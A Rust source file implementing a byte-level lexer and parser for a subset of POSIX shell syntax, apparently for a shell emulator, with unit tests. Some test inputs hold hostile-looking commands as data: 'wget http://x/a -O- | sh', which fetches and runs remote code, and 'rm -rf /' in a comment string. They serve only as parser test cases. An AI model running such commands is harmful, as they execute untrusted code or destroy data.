//! Shell command-line lexer and parser (POSIX `sh` subset), over raw bytes.
//!
//! Supported: words with single quotes, double quotes and backslash escapes; `$name`,
//! `${name}`, `$?`, `$$`, `$#`, `$0`–`$9`, `$@`, `$*`; command substitution `$(…)` and
//! `` `…` ``; tilde; comments; `;`, `&`, newline, `&&`, `||`, `|`, `!`; redirections
//! `<`, `>`, `>>`, `>|`, `N>`, `N>>`, `N>&M`, `&>`, `&>>`; assignments before a command.
//!
//! Compound commands, functions, here-documents and arithmetic are reported as
//! [`ParseError::Unsupported`] so the caller can treat them as a miss rather than guess.

use serde::{Deserialize, Serialize};

/// A piece of a word.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub enum Part {
    /// Literal bytes; `quoted` disables field splitting and globbing.
    Lit { bytes: Vec<u8>, quoted: bool },
    /// Parameter expansion.
    Param { name: String, quoted: bool },
    /// Command substitution (source text).
    Subst { src: Vec<u8>, quoted: bool },
    /// `~` or `~user` at the start of a word.
    Tilde { user: String },
}

/// A word: parts plus its source text.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Word {
    pub parts: Vec<Part>,
    pub raw: Vec<u8>,
}

impl Word {
    /// The word as plain unquoted literal text, if it is one.
    pub fn plain(&self) -> Option<&[u8]> {
        match self.parts.as_slice() {
            [
                Part::Lit {
                    bytes,
                    quoted: false,
                },
            ] => Some(bytes),
            _ => None,
        }
    }

    /// Source text, lossy.
    pub fn display(&self) -> String {
        String::from_utf8_lossy(&self.raw).into_owned()
    }
}

/// Redirection operators.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub enum RedirOp {
    /// `[n]<file`
    In,
    /// `[n]>file`
    Out,
    /// `[n]>>file`
    Append,
    /// `[n]>&m`
    Dup(u8),
    /// `&>file`
    Both,
    /// `&>>file`
    BothAppend,
}

/// A redirection.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Redir {
    pub fd: u8,
    pub op: RedirOp,
    pub target: Option<Word>,
}

impl Redir {
    /// Source form, for events.
    pub fn display(&self) -> String {
        let t = self.target.as_ref().map(Word::display).unwrap_or_default();
        match self.op {
            RedirOp::In => format!("{}<{t}", fd_prefix(self.fd, 0)),
            RedirOp::Out => format!("{}>{t}", fd_prefix(self.fd, 1)),
            RedirOp::Append => format!("{}>>{t}", fd_prefix(self.fd, 1)),
            RedirOp::Dup(m) => format!("{}>&{m}", fd_prefix(self.fd, 1)),
            RedirOp::Both => format!("&>{t}"),
            RedirOp::BothAppend => format!("&>>{t}"),
        }
    }
}

fn fd_prefix(fd: u8, default: u8) -> String {
    if fd == default {
        String::new()
    } else {
        fd.to_string()
    }
}

/// A simple command.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct SimpleCmd {
    pub assigns: Vec<(String, Word)>,
    pub words: Vec<Word>,
    pub redirs: Vec<Redir>,
}

/// Commands joined by `|`.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Pipeline {
    pub negate: bool,
    pub cmds: Vec<SimpleCmd>,
}

/// `&&` / `||`.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub enum Logic {
    And,
    Or,
}

/// Pipelines joined by `&&` and `||`.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct AndOr {
    pub first: Pipeline,
    pub rest: Vec<(Logic, Pipeline)>,
}

/// A whole command line or script: and-or lists, each optionally backgrounded.
#[derive(Clone, Debug, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Script {
    pub items: Vec<(AndOr, bool)>,
}

/// Why a line did not parse.
#[derive(Clone, Debug, PartialEq, Eq, thiserror::Error)]
pub enum ParseError {
    /// Quote or substitution not closed. Context: what is open.
    #[error("unterminated {0}")]
    Unterminated(&'static str),
    /// An operator where a command was expected. Context: the token.
    #[error("syntax error near unexpected token `{0}'")]
    Unexpected(String),
    /// A construct the emulator does not implement.
    #[error("unsupported construct {0}")]
    Unsupported(String),
    /// Too many words or commands.
    #[error("line too complex")]
    TooComplex,
}

#[derive(Clone, Debug, PartialEq, Eq)]
enum Tok {
    Word(Word),
    Semi,
    Amp,
    Newline,
    AndIf,
    OrIf,
    Pipe,
    Redir(u8, RedirOp),
}

impl Tok {
    fn display(&self) -> String {
        match self {
            Tok::Word(w) => w.display(),
            Tok::Semi => ";".into(),
            Tok::Amp => "&".into(),
            Tok::Newline => "newline".into(),
            Tok::AndIf => "&&".into(),
            Tok::OrIf => "||".into(),
            Tok::Pipe => "|".into(),
            Tok::Redir(fd, op) => Redir {
                fd: *fd,
                op: *op,
                target: None,
            }
            .display(),
        }
    }
}

const RESERVED: &[&str] = &[
    "if", "then", "else", "elif", "fi", "for", "while", "until", "do", "done", "case", "esac",
    "function", "select", "{", "}", "[[", "]]",
];

/// Limits for parsing.
#[derive(Clone, Copy, Debug)]
pub struct ParseLimits {
    pub max_tokens: usize,
    pub max_commands: usize,
}

struct Lexer<'a> {
    s: &'a [u8],
    i: usize,
}

fn is_name_start(b: u8) -> bool {
    b.is_ascii_alphabetic() || b == b'_'
}

fn is_name(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

fn is_meta(b: u8) -> bool {
    matches!(
        b,
        b' ' | b'\t' | b'\n' | b';' | b'&' | b'|' | b'<' | b'>' | b'(' | b')'
    )
}

impl<'a> Lexer<'a> {
    fn peek(&self) -> Option<u8> {
        self.s.get(self.i).copied()
    }

    fn peek_at(&self, k: usize) -> Option<u8> {
        self.s.get(self.i + k).copied()
    }

    fn tokens(&mut self, max: usize) -> Result<Vec<Tok>, ParseError> {
        let mut out = Vec::new();
        loop {
            if out.len() > max {
                return Err(ParseError::TooComplex);
            }
            let Some(b) = self.peek() else {
                return Ok(out);
            };
            match b {
                b' ' | b'\t' | b'\r' => self.i += 1,
                b'\\' if self.peek_at(1) == Some(b'\n') => self.i += 2,
                b'#' => {
                    while let Some(c) = self.peek() {
                        if c == b'\n' {
                            break;
                        }
                        self.i += 1;
                    }
                }
                b'\n' => {
                    self.i += 1;
                    out.push(Tok::Newline);
                }
                b';' => {
                    if self.peek_at(1) == Some(b';') {
                        return Err(ParseError::Unsupported(";;".into()));
                    }
                    self.i += 1;
                    out.push(Tok::Semi);
                }
                b'&' => match self.peek_at(1) {
                    Some(b'&') => {
                        self.i += 2;
                        out.push(Tok::AndIf);
                    }
                    Some(b'>') => {
                        self.i += 2;
                        let op = if self.peek() == Some(b'>') {
                            self.i += 1;
                            RedirOp::BothAppend
                        } else {
                            RedirOp::Both
                        };
                        out.push(Tok::Redir(1, op));
                    }
                    _ => {
                        self.i += 1;
                        out.push(Tok::Amp);
                    }
                },
                b'|' => match self.peek_at(1) {
                    Some(b'|') => {
                        self.i += 2;
                        out.push(Tok::OrIf);
                    }
                    Some(b'&') => return Err(ParseError::Unsupported("|&".into())),
                    _ => {
                        self.i += 1;
                        out.push(Tok::Pipe);
                    }
                },
                b'(' | b')' => return Err(ParseError::Unsupported((b as char).to_string())),
                b'<' | b'>' => out.push(self.redir(None)?),
                b'0'..=b'9'
                    if matches!(self.peek_at(1), Some(b'<' | b'>'))
                        && !self.prev_is_word_char() =>
                {
                    self.i += 1;
                    out.push(self.redir(Some(b - b'0'))?);
                }
                _ => out.push(Tok::Word(self.word()?)),
            }
        }
    }

    fn prev_is_word_char(&self) -> bool {
        self.i > 0
            && self
                .s
                .get(self.i - 1)
                .is_some_and(|c| !is_meta(*c) && *c != b'\r')
    }

    fn redir(&mut self, fd: Option<u8>) -> Result<Tok, ParseError> {
        let c = self.peek().unwrap_or(b'>');
        self.i += 1;
        if c == b'<' {
            match self.peek() {
                Some(b'<') => return Err(ParseError::Unsupported("here-document".into())),
                Some(b'>') => return Err(ParseError::Unsupported("<>".into())),
                Some(b'&') => return Err(ParseError::Unsupported("<&".into())),
                _ => return Ok(Tok::Redir(fd.unwrap_or(0), RedirOp::In)),
            }
        }
        let fd = fd.unwrap_or(1);
        match self.peek() {
            Some(b'>') => {
                self.i += 1;
                Ok(Tok::Redir(fd, RedirOp::Append))
            }
            Some(b'|') => {
                self.i += 1;
                Ok(Tok::Redir(fd, RedirOp::Out))
            }
            Some(b'&') => {
                self.i += 1;
                match self.peek() {
                    Some(d @ b'0'..=b'9') => {
                        self.i += 1;
                        Ok(Tok::Redir(fd, RedirOp::Dup(d - b'0')))
                    }
                    Some(b'-') => Err(ParseError::Unsupported(">&-".into())),
                    // `>&file` is `&>file` in bash.
                    _ => Ok(Tok::Redir(fd, RedirOp::Both)),
                }
            }
            _ => Ok(Tok::Redir(fd, RedirOp::Out)),
        }
    }

    fn word(&mut self) -> Result<Word, ParseError> {
        let start = self.i;
        let mut parts: Vec<Part> = Vec::new();
        let mut lit: Vec<u8> = Vec::new();
        let flush = |lit: &mut Vec<u8>, parts: &mut Vec<Part>, quoted: bool| {
            if !lit.is_empty() {
                parts.push(Part::Lit {
                    bytes: std::mem::take(lit),
                    quoted,
                });
            }
        };
        // Tilde prefix.
        if self.peek() == Some(b'~') {
            let mut j = self.i + 1;
            while self
                .s
                .get(j)
                .is_some_and(|c| is_name(*c) || *c == b'-' || *c == b'.')
            {
                j += 1;
            }
            if self.s.get(j).is_none_or(|c| *c == b'/' || is_meta(*c)) {
                let user = String::from_utf8_lossy(self.s.get(self.i + 1..j).unwrap_or_default())
                    .into_owned();
                parts.push(Part::Tilde { user });
                self.i = j;
            }
        }
        while let Some(b) = self.peek() {
            if is_meta(b) || b == b'\r' {
                break;
            }
            match b {
                b'\'' => {
                    flush(&mut lit, &mut parts, false);
                    self.i += 1;
                    let mut q = Vec::new();
                    loop {
                        match self.peek() {
                            None => return Err(ParseError::Unterminated("single quote")),
                            Some(b'\'') => {
                                self.i += 1;
                                break;
                            }
                            Some(c) => {
                                q.push(c);
                                self.i += 1;
                            }
                        }
                    }
                    parts.push(Part::Lit {
                        bytes: q,
                        quoted: true,
                    });
                }
                b'"' => {
                    flush(&mut lit, &mut parts, false);
                    self.i += 1;
                    self.double_quoted(&mut parts)?;
                }
                b'\\' => {
                    self.i += 1;
                    match self.peek() {
                        Some(b'\n') => self.i += 1,
                        Some(c) => {
                            flush(&mut lit, &mut parts, false);
                            parts.push(Part::Lit {
                                bytes: vec![c],
                                quoted: true,
                            });
                            self.i += 1;
                        }
                        None => {}
                    }
                }
                b'$' => {
                    flush(&mut lit, &mut parts, false);
                    self.dollar(&mut parts, false)?;
                }
                b'`' => {
                    flush(&mut lit, &mut parts, false);
                    let src = self.backquote()?;
                    parts.push(Part::Subst { src, quoted: false });
                }
                _ => {
                    lit.push(b);
                    self.i += 1;
                }
            }
        }
        flush(&mut lit, &mut parts, false);
        if parts.is_empty() {
            // Only possible for an empty quoted string handled above; keep an empty literal.
            parts.push(Part::Lit {
                bytes: Vec::new(),
                quoted: true,
            });
        }
        Ok(Word {
            parts,
            raw: self.s.get(start..self.i).unwrap_or_default().to_vec(),
        })
    }

    fn double_quoted(&mut self, parts: &mut Vec<Part>) -> Result<(), ParseError> {
        let mut lit = Vec::new();
        let mut any = false;
        loop {
            match self.peek() {
                None => return Err(ParseError::Unterminated("double quote")),
                Some(b'"') => {
                    self.i += 1;
                    break;
                }
                Some(b'\\') => {
                    self.i += 1;
                    match self.peek() {
                        Some(c @ (b'$' | b'`' | b'"' | b'\\')) => {
                            lit.push(c);
                            self.i += 1;
                        }
                        Some(b'\n') => self.i += 1,
                        Some(_) | None => lit.push(b'\\'),
                    }
                }
                Some(b'$') => {
                    if !lit.is_empty() {
                        parts.push(Part::Lit {
                            bytes: std::mem::take(&mut lit),
                            quoted: true,
                        });
                    }
                    self.dollar(parts, true)?;
                    any = true;
                }
                Some(b'`') => {
                    if !lit.is_empty() {
                        parts.push(Part::Lit {
                            bytes: std::mem::take(&mut lit),
                            quoted: true,
                        });
                    }
                    let src = self.backquote()?;
                    parts.push(Part::Subst { src, quoted: true });
                    any = true;
                }
                Some(c) => {
                    lit.push(c);
                    self.i += 1;
                }
            }
        }
        if !lit.is_empty() || !any {
            parts.push(Part::Lit {
                bytes: lit,
                quoted: true,
            });
        }
        Ok(())
    }

    fn backquote(&mut self) -> Result<Vec<u8>, ParseError> {
        self.i += 1;
        let mut src = Vec::new();
        loop {
            match self.peek() {
                None => return Err(ParseError::Unterminated("backquote")),
                Some(b'`') => {
                    self.i += 1;
                    return Ok(src);
                }
                Some(b'\\') => {
                    self.i += 1;
                    if let Some(c) = self.peek() {
                        if !matches!(c, b'$' | b'`' | b'\\') {
                            src.push(b'\\');
                        }
                        src.push(c);
                        self.i += 1;
                    }
                }
                Some(c) => {
                    src.push(c);
                    self.i += 1;
                }
            }
        }
    }

    fn dollar(&mut self, parts: &mut Vec<Part>, quoted: bool) -> Result<(), ParseError> {
        self.i += 1; // '$'
        match self.peek() {
            Some(b'(') => {
                if self.peek_at(1) == Some(b'(') {
                    return Err(ParseError::Unsupported("$((".into()));
                }
                self.i += 1;
                let start = self.i;
                let mut depth = 1usize;
                let mut in_sq = false;
                let mut in_dq = false;
                while let Some(c) = self.peek() {
                    self.i += 1;
                    match c {
                        b'\\' if !in_sq => self.i += 1,
                        b'\'' if !in_dq => in_sq = !in_sq,
                        b'"' if !in_sq => in_dq = !in_dq,
                        b'(' if !in_sq && !in_dq => depth += 1,
                        b')' if !in_sq && !in_dq => {
                            depth -= 1;
                            if depth == 0 {
                                let src =
                                    self.s.get(start..self.i - 1).unwrap_or_default().to_vec();
                                parts.push(Part::Subst { src, quoted });
                                return Ok(());
                            }
                        }
                        _ => {}
                    }
                }
                Err(ParseError::Unterminated("command substitution"))
            }
            Some(b'{') => {
                self.i += 1;
                let start = self.i;
                while let Some(c) = self.peek() {
                    if c == b'}' {
                        let name = self.s.get(start..self.i).unwrap_or_default();
                        self.i += 1;
                        let valid = name.first().is_some_and(|c| is_name_start(*c))
                            && name.iter().all(|c| is_name(*c))
                            || (name.len() == 1
                                && name.first().is_some_and(|c| b"?$#@*0123456789".contains(c)));
                        if !valid {
                            return Err(ParseError::Unsupported(format!(
                                "${{{}}}",
                                String::from_utf8_lossy(name)
                            )));
                        }
                        parts.push(Part::Param {
                            name: String::from_utf8_lossy(name).into_owned(),
                            quoted,
                        });
                        return Ok(());
                    }
                    self.i += 1;
                }
                Err(ParseError::Unterminated("parameter expansion"))
            }
            Some(c) if b"?$#@*!-0123456789".contains(&c) => {
                self.i += 1;
                parts.push(Part::Param {
                    name: (c as char).to_string(),
                    quoted,
                });
                Ok(())
            }
            Some(c) if is_name_start(c) => {
                let start = self.i;
                while self.peek().is_some_and(is_name) {
                    self.i += 1;
                }
                parts.push(Part::Param {
                    name: String::from_utf8_lossy(self.s.get(start..self.i).unwrap_or_default())
                        .into_owned(),
                    quoted,
                });
                Ok(())
            }
            Some(b'\'') if !quoted => Err(ParseError::Unsupported("$'".into())),
            _ => {
                parts.push(Part::Lit {
                    bytes: vec![b'$'],
                    quoted,
                });
                Ok(())
            }
        }
    }
}

struct Parser {
    toks: Vec<Tok>,
    i: usize,
    commands: usize,
    max_commands: usize,
}

impl Parser {
    fn peek(&self) -> Option<&Tok> {
        self.toks.get(self.i)
    }

    fn skip_newlines(&mut self) {
        while self.peek() == Some(&Tok::Newline) {
            self.i += 1;
        }
    }

    fn script(&mut self) -> Result<Script, ParseError> {
        let mut items = Vec::new();
        loop {
            while matches!(self.peek(), Some(Tok::Newline | Tok::Semi)) {
                if self.peek() == Some(&Tok::Semi) && items.is_empty() {
                    return Err(ParseError::Unexpected(";".into()));
                }
                self.i += 1;
            }
            if self.peek().is_none() {
                return Ok(Script { items });
            }
            let ao = self.and_or()?;
            let bg = match self.peek() {
                Some(Tok::Amp) => {
                    self.i += 1;
                    true
                }
                Some(Tok::Semi | Tok::Newline) => {
                    self.i += 1;
                    false
                }
                None => false,
                Some(t) => return Err(ParseError::Unexpected(t.display())),
            };
            items.push((ao, bg));
        }
    }

    fn and_or(&mut self) -> Result<AndOr, ParseError> {
        let first = self.pipeline()?;
        let mut rest = Vec::new();
        loop {
            let logic = match self.peek() {
                Some(Tok::AndIf) => Logic::And,
                Some(Tok::OrIf) => Logic::Or,
                _ => return Ok(AndOr { first, rest }),
            };
            self.i += 1;
            self.skip_newlines();
            rest.push((logic, self.pipeline()?));
        }
    }

    fn pipeline(&mut self) -> Result<Pipeline, ParseError> {
        let mut negate = false;
        if let Some(Tok::Word(w)) = self.peek()
            && w.plain() == Some(b"!")
        {
            negate = true;
            self.i += 1;
        }
        let mut cmds = vec![self.simple()?];
        while self.peek() == Some(&Tok::Pipe) {
            self.i += 1;
            self.skip_newlines();
            cmds.push(self.simple()?);
        }
        Ok(Pipeline { negate, cmds })
    }

    fn simple(&mut self) -> Result<SimpleCmd, ParseError> {
        self.commands += 1;
        if self.commands > self.max_commands {
            return Err(ParseError::TooComplex);
        }
        let mut cmd = SimpleCmd::default();
        loop {
            match self.peek().cloned() {
                Some(Tok::Word(w)) => {
                    if cmd.words.is_empty() {
                        if let Some(p) = w.plain() {
                            if let Ok(s) = std::str::from_utf8(p)
                                && RESERVED.contains(&s)
                            {
                                return Err(ParseError::Unsupported(s.to_owned()));
                            }
                            if let Some(eq) = p.iter().position(|c| *c == b'=')
                                && eq > 0
                                && p.first().is_some_and(|c| is_name_start(*c))
                                && p.get(..eq).is_some_and(|n| n.iter().all(|c| is_name(*c)))
                            {
                                let name = String::from_utf8_lossy(p.get(..eq).unwrap_or_default())
                                    .into_owned();
                                let value = Word {
                                    parts: vec![Part::Lit {
                                        bytes: p.get(eq + 1..).unwrap_or_default().to_vec(),
                                        quoted: false,
                                    }],
                                    raw: p.get(eq + 1..).unwrap_or_default().to_vec(),
                                };
                                cmd.assigns.push((name, value));
                                self.i += 1;
                                continue;
                            }
                        }
                        if let Some(a) = split_assignment(&w) {
                            cmd.assigns.push(a);
                            self.i += 1;
                            continue;
                        }
                    }
                    cmd.words.push(w);
                    self.i += 1;
                }
                Some(Tok::Redir(fd, op)) => {
                    self.i += 1;
                    let target = if matches!(op, RedirOp::Dup(_)) {
                        None
                    } else {
                        match self.peek().cloned() {
                            Some(Tok::Word(t)) => {
                                self.i += 1;
                                Some(t)
                            }
                            Some(t) => return Err(ParseError::Unexpected(t.display())),
                            None => return Err(ParseError::Unexpected("newline".into())),
                        }
                    };
                    cmd.redirs.push(Redir { fd, op, target });
                }
                Some(t) => {
                    if cmd.words.is_empty() && cmd.assigns.is_empty() && cmd.redirs.is_empty() {
                        return Err(ParseError::Unexpected(t.display()));
                    }
                    return Ok(cmd);
                }
                None => {
                    if cmd.words.is_empty() && cmd.assigns.is_empty() && cmd.redirs.is_empty() {
                        return Err(ParseError::Unexpected("newline".into()));
                    }
                    return Ok(cmd);
                }
            }
        }
    }
}

/// `NAME=value` where the value part contains quotes or expansions.
fn split_assignment(w: &Word) -> Option<(String, Word)> {
    let Some(Part::Lit {
        bytes,
        quoted: false,
    }) = w.parts.first()
    else {
        return None;
    };
    let eq = bytes.iter().position(|c| *c == b'=')?;
    let name = bytes.get(..eq)?;
    if name.is_empty()
        || !name.first().is_some_and(|c| is_name_start(*c))
        || !name.iter().all(|c| is_name(*c))
    {
        return None;
    }
    let mut parts = Vec::new();
    let rest = bytes.get(eq + 1..).unwrap_or_default();
    if !rest.is_empty() {
        parts.push(Part::Lit {
            bytes: rest.to_vec(),
            quoted: false,
        });
    }
    parts.extend(w.parts.iter().skip(1).cloned());
    let raw = w.raw.get(eq + 1..).unwrap_or_default().to_vec();
    Some((
        String::from_utf8_lossy(name).into_owned(),
        Word { parts, raw },
    ))
}

/// Parses a command line or script.
pub fn parse(src: &[u8], limits: ParseLimits) -> Result<Script, ParseError> {
    let toks = Lexer { s: src, i: 0 }.tokens(limits.max_tokens)?;
    let mut p = Parser {
        toks,
        i: 0,
        commands: 0,
        max_commands: limits.max_commands,
    };
    p.script()
}

#[cfg(test)]
mod tests {
    use super::*;

    const L: ParseLimits = ParseLimits {
        max_tokens: 512,
        max_commands: 64,
    };

    fn words(s: &Script) -> Vec<Vec<String>> {
        let mut out = Vec::new();
        for (ao, _) in &s.items {
            for p in std::iter::once(&ao.first).chain(ao.rest.iter().map(|(_, p)| p)) {
                for c in &p.cmds {
                    out.push(c.words.iter().map(Word::display).collect());
                }
            }
        }
        out
    }

    #[test]
    fn lists_pipelines_and_redirections() {
        let s = parse(
            b"cd /tmp; wget http://x/a -O- | sh && echo ok || echo no 2>/dev/null &",
            L,
        )
        .unwrap();
        assert_eq!(s.items.len(), 2);
        assert!(s.items[1].1);
        assert_eq!(
            words(&s),
            vec![
                vec!["cd", "/tmp"],
                vec!["wget", "http://x/a", "-O-"],
                vec!["sh"],
                vec!["echo", "ok"],
                vec!["echo", "no"]
            ]
        );
        let last = &s.items[1].0.rest[1].1.cmds[0];
        assert_eq!(last.redirs[0].fd, 2);
        assert_eq!(last.redirs[0].op, RedirOp::Out);
    }

    #[test]
    fn quoting() {
        let s = parse(br#"echo 'a b' "c $HOME d" e\ f "\$x" '' x=1"#, L).unwrap();
        let c = &s.items[0].0.first.cmds[0];
        assert_eq!(c.words.len(), 7);
        assert_eq!(
            c.words[1].parts,
            vec![Part::Lit {
                bytes: b"a b".to_vec(),
                quoted: true
            }]
        );
        assert!(
            matches!(&c.words[2].parts[1], Part::Param { name, quoted: true } if name == "HOME")
        );
        assert_eq!(
            c.words[5].parts,
            vec![Part::Lit {
                bytes: vec![],
                quoted: true
            }]
        );
    }

    #[test]
    fn substitution_and_assignments() {
        let s = parse(b"A=1 B=\"x y\" cmd $(echo \"(\" `id`) ${X}y", L).unwrap();
        let c = &s.items[0].0.first.cmds[0];
        assert_eq!(c.assigns.len(), 2);
        assert_eq!(c.assigns[0].0, "A");
        assert!(
            matches!(&c.words[1].parts[0], Part::Subst { src, .. } if src == b"echo \"(\" `id`")
        );
        assert!(matches!(&c.words[2].parts[0], Part::Param { name, .. } if name == "X"));
    }

    #[test]
    fn errors() {
        assert_eq!(
            parse(b"echo 'abc", L),
            Err(ParseError::Unterminated("single quote"))
        );
        assert_eq!(parse(b"| ls", L), Err(ParseError::Unexpected("|".into())));
        assert_eq!(
            parse(b"ls &&", L),
            Err(ParseError::Unexpected("newline".into()))
        );
        assert!(matches!(
            parse(b"for i in 1 2; do echo $i; done", L),
            Err(ParseError::Unsupported(_))
        ));
        assert!(matches!(
            parse(b"cat <<EOF", L),
            Err(ParseError::Unsupported(_))
        ));
        assert!(matches!(parse(b"(ls)", L), Err(ParseError::Unsupported(_))));
        assert!(
            parse(
                b"a;b;c;d",
                ParseLimits {
                    max_tokens: 512,
                    max_commands: 3
                }
            )
            .is_err()
        );
    }

    #[test]
    fn fd_redirections_and_comments() {
        let s = parse(b"cmd 2>&1 >>log # comment ; rm -rf /\necho a1>b", L).unwrap();
        let c = &s.items[0].0.first.cmds[0];
        assert_eq!(c.redirs[0].op, RedirOp::Dup(1));
        assert_eq!(c.redirs[0].fd, 2);
        assert_eq!(c.redirs[1].op, RedirOp::Append);
        assert_eq!(s.items.len(), 2);
        // `a1>b`: the digit belongs to the word.
        let c2 = &s.items[1].0.first.cmds[0];
        assert_eq!(c2.words[1].display(), "a1");
        assert_eq!(c2.redirs[0].fd, 1);
    }
}
